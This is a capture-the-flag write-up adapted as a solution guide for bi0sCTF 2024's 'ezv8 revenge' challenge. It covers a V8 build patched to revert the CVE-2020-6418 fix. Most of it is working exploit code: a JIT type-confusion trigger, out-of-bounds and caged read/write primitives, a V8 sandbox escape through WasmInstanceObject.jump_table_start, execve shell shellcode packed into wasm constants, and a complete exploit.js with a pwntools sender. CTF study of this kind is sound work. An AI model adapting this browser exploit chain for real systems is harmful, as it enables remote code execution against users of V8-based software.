# ezv8 revenge — Writeup / Solution Guide

- **Competition:** bi0sCTF 2024
- **Category:** pwn (V8 browser exploitation)
- **Points:** 500
- **Author of challenge:** spektre
- **Keywords:** V8, type confusion, CVE-2020-6418, V8 sandbox escape, wasm, shellcode

> Original detailed writeup by d0ublew (https://d0ublew.github.io). Adapted here as a step-by-step guide.

---

## TL;DR

1. The patch reverts the fix for **CVE-2020-6418** (incorrect side-effect handling in TurboFan JIT).
2. Use a `Proxy` to change an array's element kind from `HOLEY_DOUBLE_ELEMENTS` to `HOLEY_ELEMENTS` *during* a JIT'd `push()`, causing a **type confusion** that corrupts a neighboring array object's `length` field → **OOB access**.
3. Build `addrof` + caged arbitrary read/write primitives from the OOB.
4. **Escape the V8 sandbox** by overwriting the 64-bit raw pointer `WasmInstanceObject.jump_table_start` (at offset `0x48`), which points to an **RWX** page.
5. Embed `execve("/bin/sh")` shellcode inside JIT'd wasm code as `f64.const` immediates, connected by short `jmp`s.
6. Call a second (un-JIT'd) wasm export to trigger `jmp r15` → jump into the shellcode → shell → `/catflag`.

---

## 1. Challenge Structure & Connection

### 1.1 Files provided

| File | Purpose |
|------|---------|
| `d8` | V8 standalone shell, release build, version **12.2.0** (commit `970c2bf28dd`, 27 Dec 2023) |
| `snapshot_blob.bin` | V8 snapshot |
| `v8.patch` | The vulnerable patch (see §2) |
| `server.py` | TCP service that reads a JS payload and runs `./d8 <file>` |
| `ynetd` | Simple TCP wrapper exposing `run.sh` on port 5555 |
| `catflag` | Setuid binary that prints the flag (run after shell) |

### 1.2 Server protocol (`server.py`)

```python
sys.stdout.write("File size >> ")
size = int(sys.stdin.readline().strip())     # must be <= 1048576
sys.stdout.write("Data >> ")
script = sys.stdin.read(size)                 # read exactly `size` bytes
# writes script to a temp file and runs:  ./d8 <file>
```

So to send an exploit you must: **send the payload length on one line, then the raw payload bytes.** A minimal sender (`send.py`):

```python
#!/usr/bin/env python3
from pwn import *
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "target"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 5555

payload = open("exploit.js", "r").read()

io = remote(HOST, PORT)
io.recvuntil(b"File size >> ")
io.sendline(str(len(payload)).encode())
io.recvuntil(b"Data >> ")
io.send(payload)
io.interactive()
```

> **Common failure:** Repeatedly running `python3 send.py` without fixing the exploit. The payload must be a *single self-contained* JS file that triggers the bug, escapes the sandbox, and execs a shell — all in one shot. Do not rely on interactive d8.

### 1.3 Target details

- The remote `d8` is a **release** build on Ubuntu 22.04.
- After getting a shell as user `ctf`, run **`/catflag`** (it is setuid to uid 200000 which owns `/flag`).

---

## 2. Patch Analysis (CVE-2020-6418)

```diff
--- a/src/compiler/node-properties.cc
+++ b/src/compiler/node-properties.cc
@@ -448,7 +448,7 @@ NodeProperties::InferMapsResult NodeProperties::InferMapsUnsafe(
           // We reached the allocation of the {receiver}.
           return kNoMaps;
         }
-        result = kUnreliableMaps;  // JSCreate can have side-effect.
+        // result = kUnreliableMaps;  // JSCreate can have side-effect.
         break;
       }
```

This **reverts** the CVE-2020-6418 fix. `InferMapsUnsafe` tells TurboFan which `Map` (hidden class) an object will have during JIT compilation. When a `JSCreate` node is in the effect chain, the original code set `result = kUnreliableMaps` so that downstream optimizations would *not* trust the inferred map (because `JSCreate` can have side effects that transition maps). By commenting it out, the compiler will **trust the map even after a `JSCreate` side effect** — meaning if a `Proxy`/callback changes an array's element kind, the JIT'd code still treats it as the *old* kind.

**Consequence:** if an array transitions from `HOLEY_DOUBLE_ELEMENTS` (64-bit immediate values per slot) to `HOLEY_ELEMENTS` (32-bit tagged pointers per slot), the JIT'd `push()` writes a 64-bit value into memory that is now laid out as 32-bit tagged pointers — corrupting adjacent objects.

---

## 3. Triggering the Type Confusion → OOB

### 3.1 Layout idea

1. Create array `a = Array(8)` filled with doubles (element kind `HOLEY_DOUBLE_ELEMENTS`). Each slot = 8 bytes.
2. `a.pop()` so `a.length == 7` but `elements.length` stays 8 (no realloc on next push).
3. JIT-compile function `f(p)` that does `a.push(value)`.
4. On the trigger iteration, a `Proxy` `p` runs a callback during `Reflect.construct` that:
   - Sets `a[0] = {}` → transitions `a` to `HOLEY_ELEMENTS` (slots shrink to 4 bytes; `elements` is **reallocated** smaller).
   - Allocates `oob_arr = Array(1); oob_arr[0] = 1.1;` immediately after the (now smaller) `a.elements`.
5. Back in the JIT'd `f`, the `push()` still believes `a` is `HOLEY_DOUBLE_ELEMENTS` and writes an 8-byte value `0x1337133700010000` (as `4.1835592388585281e-216`) at the position where `a[7]` *would* be — which now lands on **`oob_arr`'s `length` field**, setting it to `0x8000` → OOB.

### 3.2 Trigger script (with extra helper arrays allocated in the Proxy)

```js
let conversion_buffer = new ArrayBuffer(8);
let float_view = new Float64Array(conversion_buffer);
let int_view = new BigUint64Array(conversion_buffer);

function itof(i) { int_view[0] = i; return float_view[0]; }
function ftoi(f) { float_view[0] = f; return int_view[0]; }
function lo(x)   { return x & BigInt(0xffffffff); }
function hi(x)   { return (x >> 32n) & BigInt(0xffffffff); }
function hex(i)  { return "0x" + i.toString(16); }

const THRESHOLD = 0x2000;

function f(p) {
    // 4.1835592388585281e-216 === itof(0x1337133700010000)
    a.push(Reflect.construct(function(){}, arguments, p) ? 4.1835592388585281e-216 : 0);
}

let a, oob_arr, obj_leaker, c_aar_arr, c_aaw_arr;
let jitted = false;

let p = new Proxy(Object, {
    get: function () {
        if (jitted) {
            a[0] = {};                 // transition a -> HOLEY_ELEMENTS (realloc smaller)
            oob_arr = Array(1);        // allocated right after a.elements
            oob_arr[0] = 1.1;          // gives oob_arr its own elements
            obj_leaker = [a];          // for addrof
            c_aar_arr = [2.2];         // caged arbitrary read
            c_aaw_arr = [3.3];         // caged arbitrary write
        }
        return Object.prototype;
    }
});

for (let i = 0; i <= THRESHOLD; i++) {
    a = Array(8);
    a[1] = 0.1;
    a.pop();                          // leave room so push() won't realloc
    if (i == THRESHOLD) jitted = true;
    f(p);
}
console.assert(oob_arr.length == 0x8000);
print("[+] Corrupted oob_arr.length with " + oob_arr.length);
```

> **Important:** allocate helper arrays **inside** the Proxy callback so they sit immediately after `a.elements`. Do **not** write `oob_arr = [1.1]` (literal) — the elements-preallocation differs. Use `Array(1)` then index assignment.

---

## 4. Primitives

### 4.1 OOB read/write (32-bit granularity)

```js
function oob_read32(offset) {
    let val = ftoi(oob_arr[offset >> 1]);
    return (offset % 2 == 0) ? lo(val) : hi(val);
}
function oob_write32(offset, val) {
    let temp = ftoi(oob_arr[offset >> 1]);
    let new_val = (offset % 2 == 0)
        ? itof((hi(temp) << 32n) | val)
        : itof(val << 32n | lo(temp));
    oob_arr[offset >> 1] = new_val;
}
```

### 4.2 addrof (sandbox-compressed 32-bit address)

`obj_leaker` stores an object pointer in its `elements` as a 32-bit tagged value. Reading that slot through `oob_arr` (double kind, no deref) leaks the compressed pointer.

Find the offset by scanning and matching `%DebugPrint(a)`'s address; empirically it is **`0xd`**.

```js
const OBJ_LEAKER_OFFSET = 0xd;
function addrof(o) {
    obj_leaker[0] = o;
    return oob_read32(OBJ_LEAKER_OFFSET);
}
```

### 4.3 Caged arbitrary read/write

Overwrite a helper array's `elements` pointer (a compressed, tagged pointer). Since `elements` has an 8-byte header (map+length), reading `arr[0]` reads at `elements+8`. To target address `X`, set `elements = (X - 8) | 1` (LSB tagging).

Empirical offsets (release d8): `c_aar_arr.elements` at `0x14`, `c_aaw_arr.elements` at `0x22` from `oob_arr[0]`. Verify by scanning with `oob_read32` and matching `%DebugPrint`.

```js
const c_aar_arr_elements_offset = 0x14;
const c_aaw_arr_elements_offset = 0x22;

function caged_arb_read32(addr) {
    oob_write32(c_aar_arr_elements_offset, (addr - 8n) | 1n);
    return lo(ftoi(c_aar_arr[0]));
}
function caged_arb_read64(addr) {
    oob_write32(c_aar_arr_elements_offset, (addr - 8n) | 1n);
    return ftoi(c_aar_arr[0]);
}
function caged_arb_write32(addr, val) {
    let temp = caged_arb_read32(addr + 4n);     // preserve high dword
    oob_write32(c_aaw_arr_elements_offset, (addr - 8n) | 1n);
    c_aaw_arr[0] = itof((temp << 32n) | val);
}
function caged_arb_write64(addr, val) {
    oob_write32(c_aaw_arr_elements_offset, (addr - 8n) | 1n);
    c_aaw_arr[0] = itof(val);
}
```

> These primitives are **caged** (32-bit sandbox offsets only). The V8 heap sandbox prevents corrupting raw 64-bit pointers like `ArrayBuffer.backing_store` in this version. We need a different escape — see §5.

---

## 5. Escaping the V8 Sandbox via Wasm `jump_table_start`

### 5.1 The key field

`WasmInstanceObject` stores `jump_table_start` — a **raw 64-bit pointer** to an **RWX** page (the wasm jump table). It is located at **offset `0x48`** from the `WasmInstanceObject` (visible in `%DebugPrint(instance)` output as `jump_table_start:`).

### 5.2 Control flow that uses it

When a wasm export is first called (lazily compiled), `Builtins_WasmCompileLazy` does:

```asm
add  r15, [rsi + 0x47]   ; r15 += jump_table_start  (note: field at +0x47 from tagged rsi = +0x48 untagged)
...
jmp  r15                 ; <-- RIP control if we overwrite jump_table_start
```

So overwriting `jump_table_start` gives **RIP control** via `jmp r15`. The trigger: call a wasm export that has *not yet* been JIT-compiled (e.g. a second export `pwn`).

> The first export (`main`) is JIT'd during warmup, so it won't re-trigger the lazy path. Keep `pwn` un-called until after the overwrite.

### 5.3 Locating the RWX page & shellcode offset

JIT-compile the wasm `main` (call it 10000×). The wasm constants (`f64.const`) are emitted into the RWX page as `movabs r10, imm64; vmovq xmmN, r10`. Each constant occupies:
- `movabs r10, imm64` = 10 bytes
- `vmovq xmmN, r10`  = 5 bytes
→ the *immediate value* (our shellcode bytes) sits at a fixed offset within the RWX page.

To make the constants contiguous (jumpable), pack shellcode into 6-byte blocks, each followed by a short `jmp +7` (`\xeb\x07`) to skip the `vmovq` (5 bytes) + the next `movabs` opcode (2 bytes) = 7 bytes. The 6-byte shellcode block is embedded as the low 6 bytes of an `f64.const` immediate.

### 5.4 Determining the shellcode address at runtime

```js
instance_addr = addrof(instance);
jump_table_start = instance_addr + 0x48n;
rwx_addr = caged_arb_read64(jump_table_start);   // raw 64-bit pointer (NOT caged!)
sc_addr = rwx_addr + 0x81an - 0x5n;              // offset of first constant's immediate (empirical)
```

- `rwx_addr` is a **full 64-bit** value because `jump_table_start` is a raw external pointer (not compressed) — so `caged_arb_read64` on that field returns the true address.
- The offset `0x81a` (release build) is the distance from the RWX base to the first `movabs r10, imm64` immediate. Subtract `0x5` to land inside our first shellcode block. **This offset is stable across runs of the same `d8` binary** — verify with a debugger once; it does not need to be brute-forced per-connection.
- Because `jump_table_start` low 32 bits are writable via `caged_arb_write32` (the sandbox allows writing the low word of external-pointer slots), overwriting just the low 32 bits is enough — the high 32 bits of the RWX address are unchanged.

### 5.5 Overwrite + trigger

```js
caged_arb_write32(jump_table_start, sc_addr & BigInt(2**32 - 1));  // rewrite low 32 bits
var pwn = instance.exports.pwn;   // un-JIT'd export -> hits WasmCompileLazy -> jmp r15
pwn();                            // => jumps into shellcode => shell
```

---

## 6. Shellcode inside Wasm (Floating-Number Technique)

### 6.1 Build the shellcode blocks

Goal: `execve("/bin/sh", NULL, NULL)`. Split into ≤6-byte fragments, pad to 6 bytes with NOPs, append `jmp +7`:

```python
#!/usr/bin/env python3
import struct
from pwn import *
context.arch = "amd64"

# based off shellcraft.amd64.linux.execve(path='/bin/sh')
sc = '''
    push 0x68732f6e
    pop rax
    push 0x69622f
    pop rbx
    shl rax, 24
    add rax, rbx
    xor rbx, rbx
    push rax
    mov rdi, rsp
    xor edx, edx
    xor esi, esi
    push SYS_execve
    pop rax
    syscall
'''

def packshellcode(sc, n):
    ret, cur = [], b""
    for line in sc.splitlines():
        k = asm(line)
        assert len(k) <= n
        if len(cur) + len(k) <= n:
            cur += k
        else:
            ret += [cur.ljust(6, b"\x90")]
            cur = k
    ret += [cur.ljust(6, b"\x90")]
    return ret

SC = packshellcode(sc, 6)
# ensure uniqueness of 6-byte blocks (duplicates would dedupe wasm constant pool)
assert len(set(SC)) == len(SC)

jmp = b'\xeb'
SC = [x + jmp + b"\x07" for x in SC]            # 8 bytes each -> f64
SC = [struct.unpack('<d', x)[0] for x in SC]    # to doubles

for i in SC:      print(f"f64.const {i}")
for _ in range(len(SC) - 1): print("drop")
```

### 6.2 WAT module

```wat
(module
  (func (export "main") (result f64)
    f64.const 1.617548436999262e-270
    f64.const 1.6181477269733566e-270
    f64.const 1.6305238557700824e-270
    f64.const 1.6477681441619941e-270
    f64.const 1.6456891197542608e-270
    f64.const 1.6304734321072042e-270
    f64.const 1.6305242777505848e-270
    drop drop drop drop drop drop
  )
  (func (export "pwn"))
)
```

Compile with `wat2wasm` (https://github.com/WebAssembly/wabt) and convert bytes to a JS `Uint8Array`.

### 6.3 Pre-compiled bytecode (use directly)

```js
var code = new Uint8Array([0,97,115,109,1,0,0,0,1,8,2,96,0,1,124,96,0,0,3,3,2,0,1,7,14,2,4,109,97,105,110,0,0,3,112,119,110,0,1,10,76,2,71,0,68,104,110,47,115,104,88,235,7,68,104,47,98,105,0,91,235,7,68,72,193,224,24,144,144,235,7,68,72,1,216,72,49,219,235,7,68,80,72,137,231,49,210,235,7,68,49,246,106,59,88,144,235,7,68,15,5,144,144,144,144,235,7,26,26,26,26,26,26,11,2,0,11]);
var module = new WebAssembly.Module(code);
var instance = new WebAssembly.Instance(module, {});
var wmain = instance.exports.main;
for (let j = 0; j < 10000; j++) wmain();   // JIT -> constants land on RWX page
```

---

## 7. Complete Exploit (`exploit.js`)

Put everything together. This is the **single JS file** to send to `server.py`.

```js
let conversion_buffer = new ArrayBuffer(8);
let float_view = new Float64Array(conversion_buffer);
let int_view = new BigUint64Array(conversion_buffer);

function itof(i) { int_view[0] = i; return float_view[0]; }
function ftoi(f) { float_view[0] = f; return int_view[0]; }
function lo(x)   { return x & BigInt(0xffffffff); }
function hi(x)   { return (x >> 32n) & BigInt(0xffffffff); }
function hex(i)  { return "0x" + i.toString(16); }

const THRESHOLD = 0x2000;

function f(p) {
    a.push(Reflect.construct(function(){}, arguments, p) ? 4.1835592388585281e-216 : 0);
}

let a, oob_arr, obj_leaker, c_aar_arr, c_aaw_arr;
let jitted = false;

let p = new Proxy(Object, {
    get: function () {
        if (jitted) {
            a[0] = {};
            oob_arr = Array(1);
            oob_arr[0] = 1.1;
            obj_leaker = [a];
            c_aar_arr = [2.2];
            c_aaw_arr = [3.3];
        }
        return Object.prototype;
    }
});

for (let i = 0; i <= THRESHOLD; i++) {
    a = Array(8);
    a[1] = 0.1;
    a.pop();
    if (i == THRESHOLD) jitted = true;
    f(p);
}
console.assert(oob_arr.length == 0x8000);
print("[+] Corrupted oob_arr.length with " + oob_arr.length);

function oob_read32(offset) {
    let val = ftoi(oob_arr[offset >> 1]);
    return (offset % 2 == 0) ? lo(val) : hi(val);
}
function oob_write32(offset, val) {
    let temp = ftoi(oob_arr[offset >> 1]);
    let new_val = (offset % 2 == 0)
        ? itof((hi(temp) << 32n) | val)
        : itof(val << 32n | lo(temp));
    oob_arr[offset >> 1] = new_val;
}

const OBJ_LEAKER_OFFSET = 0xd;
function addrof(o) {
    obj_leaker[0] = o;
    return oob_read32(OBJ_LEAKER_OFFSET);
}

const c_aar_arr_elements_offset = 0x14;
const c_aaw_arr_elements_offset = 0x22;

function caged_arb_read32(addr) {
    oob_write32(c_aar_arr_elements_offset, (addr - 8n) | 1n);
    return lo(ftoi(c_aar_arr[0]));
}
function caged_arb_read64(addr) {
    oob_write32(c_aar_arr_elements_offset, (addr - 8n) | 1n);
    return ftoi(c_aar_arr[0]);
}
function caged_arb_write32(addr, val) {
    let temp = caged_arb_read32(addr + 4n);
    oob_write32(c_aaw_arr_elements_offset, (addr - 8n) | 1n);
    c_aaw_arr[0] = itof((temp << 32n) | val);
}
function caged_arb_write64(addr, val) {
    oob_write32(c_aaw_arr_elements_offset, (addr - 8n) | 1n);
    c_aaw_arr[0] = itof(val);
}

/* wasm module:
 (module
   (func (export "main") (result f64)
     f64.const 1.617548436999262e-270
     f64.const 1.6181477269733566e-270
     f64.const 1.6305238557700824e-270
     f64.const 1.6477681441619941e-270
     f64.const 1.6456891197542608e-270
     f64.const 1.6304734321072042e-270
     f64.const 1.6305242777505848e-270
     drop drop drop drop drop drop)
   (func (export "pwn")))
*/
var code = new Uint8Array([0,97,115,109,1,0,0,0,1,8,2,96,0,1,124,96,0,0,3,3,2,0,1,7,14,2,4,109,97,105,110,0,0,3,112,119,110,0,1,10,76,2,71,0,68,104,110,47,115,104,88,235,7,68,104,47,98,105,0,91,235,7,68,72,193,224,24,144,144,235,7,68,72,1,216,72,49,219,235,7,68,80,72,137,231,49,210,235,7,68,49,246,106,59,88,144,235,7,68,15,5,144,144,144,144,235,7,26,26,26,26,26,26,11,2,0,11]);
var module = new WebAssembly.Module(code);
var instance = new WebAssembly.Instance(module, {});
var wmain = instance.exports.main;
for (let j = 0; j < 10000; j++) wmain();

instance_addr = addrof(instance);
jump_table_start = instance_addr + 0x48n;
rwx_addr = caged_arb_read64(jump_table_start);
sc_addr = rwx_addr + 0x81an - 0x5n;
print("[+] Shellcode @ " + hex(sc_addr + 0x5n));

print("[+] Overwriting WasmInstanceObject jump_table_start");
caged_arb_write32(jump_table_start, sc_addr & BigInt(2**32 - 1));

var pwn = instance.exports.pwn;   // triggers WasmCompileLazy -> jmp r15 -> shellcode
print("[+] Executing shellcode");
pwn();
```

### Sender (`send.py`)

```python
#!/usr/bin/env python3
from pwn import *

payload = open("exploit.js").read()
io = remote("target", 5555)
io.recvuntil(b"File size >> ")
io.sendline(str(len(payload)).encode())
io.recvuntil(b"Data >> ")
io.send(payload)
io.interactive()
```

---

## 8. Run & Capture the Flag

```console
$ python3 send.py
[+] Opening connection to target on port 5555: Done
[+] Corrupted oob_arr.length with 32768
[+] Shellcode @ 0x...
[+] Overwriting WasmInstanceObject jump_table_start
[+] Executing shellcode
$ id
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
$ /catflag
***REDACTED***
```

Then submit the flag printed by `/catflag` to the flag checker.

---

## 9. Offset Notes / Debugging Tips

- **V8 version:** 12.2.0, commit `970c2bf28dd`. Build debug `d8` locally (see appendix) to confirm offsets; the release `d8` provided is what runs remote.
- **Offsets that matter (release build):**
  - `OBJ_LEAKER_OFFSET = 0xd` (oob_arr slot index to `obj_leaker[0]`)
  - `c_aar_arr_elements_offset = 0x14`
  - `c_aaw_arr_elements_offset = 0x22`
  - `WasmInstanceObject.jump_table_start` at `instance + 0x48`
  - shellcode immediate offset inside RWX page: `0x81a` (then `-0x5` to enter the block)
- If the exploit stops at `console.assert(oob_arr.length == 0x8000)` failing, the layout shifted — re-scan offsets with:
  ```js
  for (let i = 0; i < 0x40; i++) print(hex(i), hex(oob_read32(i)));
  ```
  and match against `%DebugPrint` addresses (requires `--allow-natives-syntax` and a debug `d8`).
- The `jump_table_start` low-32 write is sufficient because the RWX page high 32 bits don't change between runs.
- Use `eval("%SystemBreak()")` (debug d8 only) to break into GDB mid-script for layout verification.

### Appendix: Building debug d8

```sh
git clone https://chromium.googlesource.com/chromium/tools/depot_tools.git
export PATH="$(pwd)/depot_tools:$PATH"
fetch v8
cd v8
./build/install-build-deps.sh
git checkout 970c2bf28dd
git apply v8.patch
gclient sync
./tools/dev/v8gen.py x64.debug
ninja -C ./out.gn/x64.debug
./out.gn/x64.debug/d8 --allow-natives-syntax --shell
```

---

## 10. References

- CVE-2020-6418 root-cause analysis: https://starlabs.sg/blog/2022-12-deconstructing-and-exploiting-cve-2020-6418
- Project Zero RCA: https://googleprojectzero.github.io/0days-in-the-wild/0day-RCAs/2020/CVE-2020-6418.html
- Wasm-based V8 sandbox escape (numencyberlabs): https://medium.com/@numencyberlabs/use-wasm-to-bypass-latest-chrome-v8sbx-again-639c4c05b157
- wabt toolkit: https://github.com/WebAssembly/wabt
- Original writeup (d0ublew): https://d0ublew.github.io/writeups/bi0s-2024/pwn/ezv8-revenge/index.html